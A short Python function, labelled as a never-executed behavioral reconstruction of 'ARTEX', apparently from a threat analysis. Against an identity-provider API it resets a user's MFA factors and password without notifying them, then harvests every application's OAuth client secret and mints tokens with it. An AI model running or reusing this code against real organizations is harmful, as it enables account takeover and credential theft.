# Behavioral reconstruction, not recovered ARTEX source. Never executed.
# The caller supplies an authenticated HTTP session and an organization URL.
def identity_actions(session, origin, user):
    session.post(f'{origin}/api/v1/users/{user}/lifecycle/reset_factors')
    session.post(f'{origin}/api/v1/users/{user}/lifecycle/reset_password?sendEmail=false')
    applications = session.get(f'{origin}/api/v1/apps').json()
    for application in applications:
        oauth = application.get('credentials', {}).get('oauthClient', {})
        secret = oauth.get('client_secret')
        if secret:
            session.post(f'{origin}/oauth2/v1/token', data={
                'grant_type': 'client_credentials',
                'client_id': oauth['client_id'],
                'client_secret': secret,
            })
